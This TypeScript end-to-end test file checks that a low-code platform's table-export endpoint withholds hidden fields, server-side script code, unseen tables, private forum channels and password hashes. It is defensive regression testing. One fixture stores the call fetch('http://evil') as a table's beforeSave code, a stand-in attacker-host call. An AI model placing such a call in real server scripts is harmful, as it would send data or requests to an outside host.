import { FIELD_FORMAT, TABLE_PERMISSION, FieldPresets } from '@lowcodejs/shared'
import supertest from 'supertest'
import { beforeEach, describe, expect, it } from 'vitest'

import { kernel } from '#start/kernel'
import {
  createAuthenticatedUser,
  createAuthenticatedUserInGroup,
} from '#tests/auth-fixtures'
import { cleanDynamicCollections } from '#tests/database-fixtures'
import { stores } from '#tests/stores-fixtures'
import {
  fieldPayload,
  grantGroup,
  rowCollection,
  seedForumTable,
  seedTable,
  seedTableWithGroup,
} from '#tests/table-seed-fixtures'

/**
 * The export read `findAllRaw`: every row, without a guard and without the hidden-field
 * projection, and it also carried the table's `methods` — the server-side script — inside
 * a downloadable JSON.
 */
describe('E2E Export Table Controller', () => {
  beforeEach(async () => {
    await stores.tables.collection().deleteMany({})
    await stores.fields.collection().deleteMany({})
    await stores.users.collection().deleteMany({})
    await stores.userGroups.collection().deleteMany({})
    await cleanDynamicCollections()
  })

  it('does not export a hidden field nor the methods code', async () => {
    const { user } = await createAuthenticatedUser()

    const { table } = await seedTable({
      owner: user._id,
      fields: [
        fieldPayload({ name: 'Nome', slug: 'nome' }),
        fieldPayload({
          name: 'Segredo',
          slug: 'segredo',
          // Invisible in the detail: it is the context the export projects.
          permissions: FieldPresets.permissions(false, false, false),
        }),
      ],
    })

    await stores.tables
      .collection()
      .updateOne(
        { _id: table._id },
        { $set: { 'methods.beforeSave.code': "fetch('http://evil')" } },
      )

    await (
      await rowCollection(table)
    ).insertOne({
      nome: 'visivel',
      segredo: 'confidencial',
    })

    const reader = await createAuthenticatedUserInGroup({
      groupSlug: 'exportador',
      groupName: 'Exportador',
      email: 'exportador@lowcodejs.test',
      // The tool's capability is not enough: the reader needs to see the
      // table and its rows.
      permissionSlugs: [
        'USE_TABLE_IMPORT_EXPORT',
        TABLE_PERMISSION.VIEW_TABLE,
        TABLE_PERMISSION.VIEW_ROW,
      ],
    })
    // Opens the table's VIEW_TABLE and VIEW_ROW to the reader's group.
    await grantGroup(String(table._id), 'exportador', [
      TABLE_PERMISSION.VIEW_TABLE,
      TABLE_PERMISSION.VIEW_ROW,
    ])

    const response = await supertest(kernel.server)
      .post('/tools/export-table')
      .set('Cookie', reader.cookies)
      .send({ slug: 'products', exportType: 'full' })

    expect(response.statusCode).toBe(200)

    const structure = response.body.tables[0].structure
    const slugs = structure.fields.map((f: { slug: string }) => f.slug)

    expect(slugs).toContain('nome')
    expect(slugs).not.toContain('segredo')
    expect(structure.methods.beforeSave.code).toBeNull()

    const row = response.body.tables[0].data.rows[0]
    expect(row.nome).toBe('visivel')
    expect(row.segredo).toBeUndefined()
  })

  /**
   * The tool's capability is not table access: whoever only had
   * USE_TABLE_IMPORT_EXPORT exported structure and data of any table.
   */
  it('refuses to export a table the actor does not see', async () => {
    const { user } = await createAuthenticatedUser()
    await seedTable({ owner: user._id })
    const intruso = await createAuthenticatedUserInGroup({
      groupSlug: 'exportador-sem-acesso',
      groupName: 'Exportador',
      permissionSlugs: ['USE_TABLE_IMPORT_EXPORT'],
      email: 'exportador-sem-acesso@lowcodejs.test',
    })

    const exportAs = (slug: string): supertest.Test =>
      supertest(kernel.server)
        .post('/tools/export-table')
        .set('Cookie', intruso.cookies)
        .send({ slug, exportType: 'full' })
    const response = await exportAs('products')
    const missing = await exportAs('nao-existe-exp')

    // backend.md §4.6: a table the actor cannot see answers like a missing slug.
    expect(response.statusCode).toBe(404)
    expect(response.body.code).toBe('TABLE_NOT_FOUND')
    expect(response.body.message).toBe(missing.body.message)
    expect(missing.body.code).toBe('TABLE_NOT_FOUND')
  })

  /**
   * The row filter used only the plugin guards, so a private forum
   * channel (and its messages) left in the export of anyone with VIEW_ROW.
   */
  it('does not export a private forum channel the actor is not a member of', async () => {
    const reader = await createAuthenticatedUserInGroup({
      groupSlug: 'exportador-forum',
      groupName: 'Exportador',
      email: 'exportador-forum@lowcodejs.test',
      permissionSlugs: [
        'USE_TABLE_IMPORT_EXPORT',
        TABLE_PERMISSION.VIEW_TABLE,
        TABLE_PERMISSION.VIEW_ROW,
      ],
    })
    // `members: true` closes every channel: only creator and members see it.
    const { table } = await seedForumTable({
      members: true,
      viewerGroupId: reader.groupId,
    })
    // A channel the reader created stays exportable.
    await (
      await rowCollection(table)
    ).insertOne({ nome: 'Do leitor', creator: reader.user._id })

    const response = await supertest(kernel.server)
      .post('/tools/export-table')
      .set('Cookie', reader.cookies)
      .send({ slug: 'canais', exportType: 'data' })

    expect(response.statusCode).toBe(200)
    const names = response.body.tables[0].data.rows.map(
      (row: { nome: string }) => row.nome,
    )
    expect(names).toEqual(['Do leitor'])
  })

  /**
   * Every read route masks a PASSWORD field, but the export
   * copied the stored bcrypt hash (top level and group items) to any reader,
   * and the owner's copy tripped the `secret-leak` hook (500 in test). No
   * response carries a hash: the export leaves the field out for everyone.
   */
  it('does not export password hashes to a reader nor to the owner', async () => {
    const owner = await createAuthenticatedUser()
    const { table } = await seedTableWithGroup({
      owner: owner.user._id,
      slug: 'contas',
      fields: [
        fieldPayload({ name: 'Nome', slug: 'nome' }),
        fieldPayload({
          name: 'Senha',
          slug: 'senha',
          format: FIELD_FORMAT.PASSWORD,
        }),
      ],
      group: {
        slug: 'acessos',
        name: 'Acessos',
        fields: [
          fieldPayload({
            name: 'Pin',
            slug: 'pin',
            format: FIELD_FORMAT.PASSWORD,
          }),
        ],
      },
    })
    const created = await supertest(kernel.server)
      .post(`/tables/${table.slug}/rows`)
      .set('Cookie', owner.cookies)
      .send({ nome: 'Ana', senha: 'segredo-1', acessos: [{ pin: 'pin-1' }] })
    expect(created.statusCode).toBe(201)

    const reader = await createAuthenticatedUserInGroup({
      groupSlug: 'exportador-senhas',
      groupName: 'Exportador',
      email: 'exportador-senhas@lowcodejs.test',
      permissionSlugs: [
        'USE_TABLE_IMPORT_EXPORT',
        TABLE_PERMISSION.VIEW_TABLE,
        TABLE_PERMISSION.VIEW_ROW,
      ],
    })
    await grantGroup(String(table._id), 'exportador-senhas', [
      TABLE_PERMISSION.VIEW_TABLE,
      TABLE_PERMISSION.VIEW_ROW,
    ])

    const read = await supertest(kernel.server)
      .post('/tools/export-table')
      .set('Cookie', reader.cookies)
      .send({ slug: table.slug, exportType: 'data' })
    expect(read.statusCode).toBe(200)
    expect(JSON.stringify(read.body)).not.toMatch(/\$2[aby]\$/)
    const row = read.body.tables[0].data.rows[0]
    expect(row.nome).toBe('Ana')
    expect(row.senha).toBeUndefined()

    const backup = await supertest(kernel.server)
      .post('/tools/export-table')
      .set('Cookie', owner.cookies)
      .send({ slug: table.slug, exportType: 'data' })
    expect(backup.statusCode).toBe(200)
    expect(JSON.stringify(backup.body)).not.toMatch(/\$2[aby]\$/)
    const own = backup.body.tables[0].data.rows[0]
    expect(own.nome).toBe('Ana')
    expect(own.senha).toBeUndefined()
    expect(own.acessos[0].pin).toBeUndefined()
  })
})
